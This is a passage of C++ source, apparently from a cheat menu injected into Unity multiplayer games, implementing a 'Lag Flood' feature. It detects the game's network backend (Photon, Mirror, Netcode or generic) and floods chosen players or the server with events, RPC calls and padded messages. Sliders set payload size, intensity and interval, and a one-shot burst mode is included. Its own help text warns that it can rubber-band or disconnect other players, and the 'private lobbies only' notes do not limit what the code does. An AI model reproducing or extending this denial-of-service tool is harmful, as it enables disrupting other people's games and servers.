            if (!inst || !IsAlive(inst)) continue;
            void* cls = LClassOf(inst);
            const void* cur = cls;
            for (int depth = 0; cur && depth < 6; depth++) {
                void* iter = nullptr;
                const void* m = nullptr;
                while ((m = api.class_get_methods(cur, &iter))) {
                    const char* mn = api.method_get_name ? api.method_get_name(m) : nullptr;
                    if (!mn || !*mn) continue;
                    std::string lower;
                    for (const char* c = mn; *c; c++) lower.push_back((char) std::tolower((unsigned char) *c));
                    if (lower.find("send") == std::string::npos &&
                        lower.find("flush") == std::string::npos &&
                        lower.find("sync") == std::string::npos) continue;
                    if (lower.find("disconnect") != std::string::npos ||
                        lower.find("kick") != std::string::npos ||
                        lower.find("destroy") != std::string::npos ||
                        lower.find("shutdown") != std::string::npos ||
                        lower.find("quit") != std::string::npos ||
                        lower.find("leave") != std::string::npos) continue;
                    uint32_t pc = api.method_get_param_count ? api.method_get_param_count(m) : 1;
                    if (pc != 0) continue;
                    MethodRef mr = LMakeMethod(cur, m, mn);
                    if (!mr.valid()) continue;
                    for (int k = 0; k < count && sent < 500; k++) {
                        void* exc = nullptr;
                        api.runtime_invoke(mr.info, inst, nullptr, &exc);
                        if (exc) break;
                        sent++;
                    }
                    if (sent > 0) return true;
                }
                cur = api.class_get_parent(cur);
            }
        }
    }
    g_lag.lastError = "generic transport has no callable send method";
    return false;
}

// ---------------------------------------------------------------------------
// dispatcher
// ---------------------------------------------------------------------------
bool LSendBatch(int count, int& sent) {
    sent = 0;
    LDetectBackend();
    std::vector<int> actors;
    std::vector<void*> players;
    LResolveTargets(actors, players);
    g_lag.lastActors = actors;
    g_lag.lastPlayers = players;

    int method = g_lag.method;
    if (method == LM_AUTO) {
        switch (g_lag.backend) {
            case LB_PHOTON: method = LM_PHOTON_EVENTS; break;
            case LB_MIRROR: method = LM_MIRROR; break;
            case LB_NETCODE: method = LM_NGO; break;
            default: method = LM_GENERIC; break;
        }
    }
    bool ok = false;
    switch (method) {
        case LM_PHOTON_EVENTS: ok = LPhotonEventBatch(actors, count, sent); break;
        case LM_PHOTON_RPC: ok = LPhotonRpcBatch(actors, players, count, sent); break;
        case LM_MIRROR: ok = LMirrorSendBatch(count, sent); break;
        case LM_NGO: ok = LNgoRpcBatch(count, sent); break;
        case LM_GENERIC:
        default: ok = LGenericBatch(actors, players, count, sent); break;
    }
    g_lag.sentLast = sent;
    g_lag.sentTotal += sent;
    if (!ok) {
        g_lag.failStreak++;
        if (g_menu && g_menu->realNow >= g_lag.nextErrorLog) {
            g_lag.nextErrorLog = g_menu->realNow + 4.f;
            Log("lag: send failed (%s) backend=%s method=%s", g_lag.lastError.c_str(),
                g_lag.backendName.c_str(), kMethodNames[method]);
        }
    } else {
        g_lag.failStreak = 0;
    }
    return ok;
}

std::string LStatusLine() {
    LDetectBackend();
    LRefreshTargetList(false);
    std::string target;
    if (g_lag.targetMode == LT_ALL) target = "All players";
    else if (g_lag.targetMode == LT_NEAREST) target = "Nearest player";
    else if (g_lag.targetMode == LT_AIMED) target = "Aimed player";
    else {
        if (g_lag.selected >= 0 && g_lag.selected < (int) g_lag.targets.size())
            target = g_lag.targets[g_lag.selected].name;
        else target = "Selected (none)";
    }
    int method = g_lag.method;
    if (method == LM_AUTO) {
        switch (g_lag.backend) {
            case LB_PHOTON: method = LM_PHOTON_EVENTS; break;
            case LB_MIRROR: method = LM_MIRROR; break;
            case LB_NETCODE: method = LM_NGO; break;
            default: method = LM_GENERIC; break;
        }
    }
    char buf[512];
    snprintf(buf, sizeof(buf),
             "Lag %s | %s (%s) | target: %s | method: %s | sent: %lld | players: %d%s%s",
             g_lag.floodOn ? "ON" : "OFF", g_lag.backendName.c_str(), g_lag.backendDetail.c_str(),
             target.c_str(), kMethodNames[method], g_lag.sentTotal, (int) g_lag.targets.size(),
             g_lag.lastError.empty() ? "" : " | ", g_lag.lastError.c_str());
    return std::string(buf);
}

void LUpdateToggleMod() {
    if (!g_menu) return;
    if (auto* m = g_menu->FindMod("lag_flood")) m->enabled = g_lag.floodOn;
}

void LSetFlood(bool on) {
    g_lag.floodOn = on;
    g_lag.nextFloodAt = 0.f;
    LUpdateToggleMod();
}

} // namespace

// ---------------------------------------------------------------------------
// mods
// ---------------------------------------------------------------------------
void Menu::BuildLagMods() {
    g_lag.backendScanned = false;
    g_lag.floodOn = false;
    g_lag.targetMode = LT_ALL;
    g_lag.selected = 0;
    g_lag.method = LM_AUTO;
    g_lag.payloadIdx = 1;
    g_lag.intensity = 10.f;
    g_lag.interval = 0.08f;
    g_lag.sentTotal = 0;
    g_lag.sentLast = 0;
    g_lag.lastError.clear();
    g_lag.targets.clear();
    g_lag.seq = 0;

    if (auto* m = AddMod(12, "lag_target_mode", "Lag Target", ModType::Cycle, nullptr, nullptr,
                         [this](int idx) {
                             g_lag.targetMode = idx < 0 ? 0 : (idx > 3 ? 3 : idx);
                             g_lag.nextTargetRefresh = 0.f;
                         },
                         {"All Players", "Nearest Player", "Aimed Player", "Selected Player"},
                         false, nullptr,
                         "Who the lag methods are aimed at. Photon backends can target a single actor; "
                         "Mirror/Netcode floods are server-bound and affect the lobby. If the target cannot "
                         "be resolved the menu falls back to all players.")) {
        m->dynValue = []() {
            if (g_lag.targetMode == LT_SELECTED && g_lag.selected >= 0 &&
                g_lag.selected < (int) g_lag.targets.size())
                return g_lag.targets[g_lag.selected].name;
            return std::string();
        };
    }
    AddMod(12, "lag_next_target", "Target: Next Player", ModType::Action, nullptr, [this]() {
        LRefreshTargetList(true);
        if (g_lag.targets.empty()) { Notify("No players found", 2.f); return; }
        g_lag.selected = (g_lag.selected + 1) % (int) g_lag.targets.size();
        g_lag.targetMode = LT_SELECTED;
        if (auto* m = FindMod("lag_target_mode")) m->cycleIndex = LT_SELECTED;
        Notify("Lag target: " + g_lag.targets[g_lag.selected].name, 2.f);
    }, nullptr, {}, false, nullptr,
        "Cycles the selected player forward and switches the target mode to Selected Player.");
    AddMod(12, "lag_prev_target", "Target: Previous Player", ModType::Action, nullptr, [this]() {
        LRefreshTargetList(true);
        if (g_lag.targets.empty()) { Notify("No players found", 2.f); return; }
        g_lag.selected = (g_lag.selected + (int) g_lag.targets.size() - 1) % (int) g_lag.targets.size();
        g_lag.targetMode = LT_SELECTED;
        if (auto* m = FindMod("lag_target_mode")) m->cycleIndex = LT_SELECTED;
        Notify("Lag target: " + g_lag.targets[g_lag.selected].name, 2.f);
    }, nullptr, {}, false, nullptr,
        "Cycles the selected player backward and switches the target mode to Selected Player.");
    AddMod(12, "lag_status", "Lag Status / Players", ModType::Action, nullptr, [this]() {
        LRefreshTargetList(true);
        std::string s = LStatusLine();
        if (!g_lag.targets.empty()) {
            s += " | ";
            for (size_t i = 0; i < g_lag.targets.size() && i < 5; i++) {
                if (i) s += ", ";
                s += g_lag.targets[i].name;
            }
            if (g_lag.targets.size() > 5) s += ", ...";
        }
        Notify(s, 6.f);
        Log("lag status: %s", s.c_str());
    }, nullptr, {}, false, nullptr,
        "Shows the detected network backend, current target and method, total events sent, "
        "and the names of up to five other players in the lobby.");
    AddMod(12, "lag_method", "Lag Method", ModType::Cycle, nullptr, nullptr, [this](int idx) {
        g_lag.method = idx < 0 ? 0 : (idx > 5 ? 0 : idx);
    }, {"Auto (best backend)", "Photon Targeted Events", "Photon RPC Storm",
        "Mirror Message Flood", "Netcode RPC Flood", "Generic Sync Storm"}, false, nullptr,
        "Auto picks the best method for the detected transport. Photon Targeted Events sends "
        "custom events only to the chosen actor(s); Photon RPC Storm calls PhotonView.RPC on a "
        "real view; Mirror/Netcode flood the server connection with transport messages; Generic "
        "tries Svyaz/LiteNetLib send methods. Private/offline lobbies only.");
    AddMod(12, "lag_payload", "Lag Payload Size", ModType::Cycle, nullptr, nullptr, [this](int idx) {
        g_lag.payloadIdx = idx < 0 ? 0 : (idx > 4 ? 4 : idx);
    }, {"96 B", "192 B (default)", "320 B", "480 B", "768 B"}, false, nullptr,
        "Size of each padding payload. Larger payloads consume more bandwidth but Photon rejects "
        "events above its configured event-size limit; lower the size if no events are sent.");
    AddSlider(12, "lag_intensity", "Lag Intensity", 1.f, 40.f, 1.f, 10.f,
              [this](float v) { g_lag.intensity = v; }, "x", 0,
              "How many flood events are sent per burst. 10 is a light stream; 40 is heavy.");
    AddSlider(12, "lag_interval", "Lag Interval", 0.02f, 0.75f, 0.01f, 0.08f,
              [this](float v) { g_lag.interval = v; }, "s", 2,
              "Seconds between flood bursts while Lag Flood is ON. 0.02 s is the most aggressive "
              "setting; 0.75 s is a slow trickle.");
    AddMod(12, "lag_flood", "Lag Flood", ModType::Toggle, [this](bool on) {
        LSetFlood(on);
        if (on) {
            LRefreshTargetList(true);
            Notify("Lag Flood ON - " + LStatusLine(), 4.f);
        } else {
            Notify("Lag Flood OFF", 1.6f);
        }
    }, nullptr, nullptr, {}, true, nullptr,
        "Continuously sends lag traffic using the selected target, method, payload and interval. "
        "DANGER: private/offline lobbies only; this can rubber-band or disconnect other players.");
    AddMod(12, "lag_burst", "Lag Burst (one shot)", ModType::Action, nullptr, [this]() {
        LDetectBackend();
        LRefreshTargetList(true);
        int n = (int) (g_lag.intensity * 25.f);
        if (n < 25) n = 25;
        if (n > 600) n = 600;
        int sent = 0;
        bool ok = LSendBatch(n, sent);
        char b[256];
        snprintf(b, sizeof(b), "Lag burst: %d event(s) via %s%s%s", sent, g_lag.backendName.c_str(),
                 g_lag.lastError.empty() ? "" : " | ", g_lag.lastError.c_str());
        Notify(b, 3.f);
        Log("lag burst: ok=%d sent=%d total=%lld", ok ? 1 : 0, sent, g_lag.sentTotal);
    }, nullptr, {}, true, nullptr,
        "Sends one large burst immediately (intensity x 25 events, capped at 600). Useful for a "
        "single hit without leaving Lag Flood running.");
    AddMod(12, "lag_stop", "Stop Lag / Reset Counters", ModType::Action, nullptr, [this]() {
        LSetFlood(false);
        g_lag.sentLast = 0;
        g_lag.lastError.clear();
        Notify("Lag stopped, counters cleared", 2.f);
    }, nullptr, {}, false, nullptr,
        "Turns Lag Flood off, stops future bursts and clears the error/status counters. Does not "
        "change the selected target, method or payload.");

    // The flood toggle is driven by both the mod and the Stop action.
    if (auto* m = FindMod("lag_flood")) m->enabled = false;
    if (auto* m = FindMod("lag_payload")) m->cycleIndex = g_lag.payloadIdx;
}

void Menu::LagTick(float rd) {
    (void) rd;
    if (!g_lag.floodOn) return;
    float now = realNow;
    if (now < g_lag.nextFloodAt) return;
    g_lag.nextFloodAt = now + (g_lag.interval > 0.01f ? g_lag.interval : 0.01f);
    int count = (int) g_lag.intensity;
    if (count < 1) count = 1;
    if (count > 200) count = 200;
    int sent = 0;
    LSendBatch(count, sent);
}

void Menu::LagReset() {
    g_lag.floodOn = false;
    g_lag.nextFloodAt = 0.f;
    g_lag.targetMode = LT_ALL;
    g_lag.selected = 0;
    g_lag.method = LM_AUTO;
    g_lag.payloadIdx = 1;
    g_lag.intensity = 10.f;
    g_lag.interval = 0.08f;
    g_lag.sentLast = 0;
    g_lag.lastError.clear();
    g_lag.lastResolveNote.clear();
    if (auto* m = FindMod("lag_flood")) m->enabled = false;
    if (auto* m = FindMod("lag_target_mode")) m->cycleIndex = LT_ALL;
    if (auto* m = FindMod("lag_method")) m->cycleIndex = LM_AUTO;
    if (auto* m = FindMod("lag_payload")) m->cycleIndex = g_lag.payloadIdx;
}

} // namespace UM
